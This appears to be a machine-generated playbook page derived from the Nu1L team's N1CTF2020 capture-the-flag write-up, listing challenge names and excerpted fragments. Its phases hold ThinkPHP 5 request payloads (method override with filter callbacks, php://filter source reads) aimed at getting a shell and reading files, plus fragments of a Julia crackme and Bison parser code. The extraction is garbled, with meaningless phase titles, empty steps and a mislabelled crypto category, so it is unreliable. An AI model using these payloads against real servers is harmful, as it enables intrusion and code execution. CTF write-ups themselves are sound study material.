# N1CTF2020 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C06DC3B8E5A72E91`
> Repository: Nu1LCTF/n1ctf-2020
> Original path: N1CTF2020 Writeup By Nu1L.pdf
> Source: https://github.com/Nu1LCTF/n1ctf-2020/blob/f94ed856f201171b6e9978b3b22a087a7b3e744e/N1CTF2020%20Writeup%20By%20Nu1L.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** N 1 CTF 2020 Writeup By Nu 1 L.pdf
**Difficulty:** 

## Description

signin GinDriver Design Information Gathering Webauthn Reverse Engineering Identity Forgery Arbitrary File Uploading Arbitrary File Reading Get Shell Easy_tp5 Expected solution Unexpected 1 Unexpected 2 Unexpected 3 Unexpected 4 It's half expected 5 Zabbix_fun Docker_manager The King Of Phish Victim Bot UserA-PC DC Pwn SignIn EasyWrite Babyrouter Unexcepted Excepted Escape Echoserver Kemu

## Concept

signin GinDriver Design Information Gathering Webauthn Reverse Engineering Identity Forgery Arbitrary File Uploading Arbitrary File Reading Get Shell Easy_tp5 Expected solution Unexpected 1 Unexpected 2 Unexpected 3 Unexpected 4 It's half expected 5 Zabbix_fun Docker_manager The King Of Phish Victim Bot UserA-PC DC Pwn SignIn EasyWrite Babyrouter Unexcepted Excepted Escape Echoserver Kemu

## Objective

Reproduce the documented solution for N1CTF2020 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- can be used, and then getshell with
- , but
- .
- Unexpected 1

## Tools

burpsuite, curl, netcat, python, pwntools, gdb, strings, file, binwalk, ghidra, radare2, git, impacket, frida, pycryptodome, z3

## Phases

### exploitation: can be used, and then getshell with

; ;

**Expected:** test
phpinfo()
//

### analysis: , but

; ;

**Expected:** ../public/test
phpinfo()
//

### analysis: .

; ;

**Expected:** a
"/../../public/test".phpinfo()

### analysis: Unexpected 1

;

**Expected:** _method=__construct&method=GET&server[]=1&filter[]=think\Build::module&get[]=index/
...
/../../public//?>

### analysis: from

; ;

**Expected:** vidar
team
...
b=../public/./&_method=__construct&filter=think\Build::moudle&a=1&method=GET
...
b=php://filter/read=string.rot13/resource=.//controller/Index.php&_method=__construct&filter=think\__include_file&a=1&method=G
ET

### analysis: . Just

; ;

**Expected:** push rbp
mov rbp, rsp
sub rsp, xh
55 48 89 E5 48
n1ctf

### exploitation: It's trival to solve these parts after the check logic is understood. Here is the source code:

⊻ ⊻ ⊻ ⊻ ⊻ ⊻ ⊻

**Expected:** module crackme
...
Base.@ccallable function julia_main()::Cint
try
real_main()
catch
Base.invokelatest(Base.display_error, Base.catch_stack())
return 1
end
return 0
end
...
function check1(word)
if word != "n0w"
return false
else
return true
...
end
end
...
function check2(word)
if length(word) != 3
return false
end
dest = [232, 222, 196]
for i = 1:3
if Int(word[i])
...
177 != dest[i]
return false
end
end
return true
end
...
function check3(word)
if length(word) != 4
return false
end
num = reinterpret(Int32, <REDACTED_FLAG>(word))[1]
if num % 4919 != 2303 || num % 6361 != 4186 || num % 9311 != 5525
return false
else
return true
end
#if word != "kN0w"
# return false
#else
# return true
#end
end
...
function check4(word)
if length(word) != 5
return false
end
dest = UInt8[0x59, 0xbe, 0x62, 0xfa, 0x04]
l = <REDACTED_FLAG>(word)
l[3] = (l[3]>5)
l[1] = (l[1]>6)
l[4] = l[4]
...
l[3]
...
l[1]
l[2] = l[2]
...
l[5]
...
(l[1]>4)
l[1] = l[1]
...
l[5]
...
(l[2]>1)
if l != dest
return false
else
return true
end
#if word != "juL1@"
# return false
#else
# return true
#end
end
...
function check5(word)
if length(word) !

### analysis: The template as blow:

。。。。。。。。。

**Expected:** Otherwise, the following line sets YYVAL to garbage.
This behavior is undocumented and Bison
users should not rely upon it. Assigning to YYVAL
unconditionally makes the parser a bit smaller, and it avoids a
GCC warning that YYVAL may be used uninitialized. */
yyval = yyvsp[1-yylen];
...
YY_REDUCE_PRINT (yyn);
switch (yyn)
{
case 2:

### analysis: Case ABCDEFGHI

;

**Expected:** shuffle($file_contents)

## Source

- Repository: `Nu1LCTF/n1ctf-2020`
- Path: `N1CTF2020 Writeup By Nu1L.pdf`
- Commit: `f94ed856f201171b6e9978b3b22a087a7b3e744e`
- URL: https://github.com/Nu1LCTF/n1ctf-2020/blob/f94ed856f201171b6e9978b3b22a087a7b3e744e/N1CTF2020%20Writeup%20By%20Nu1L.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
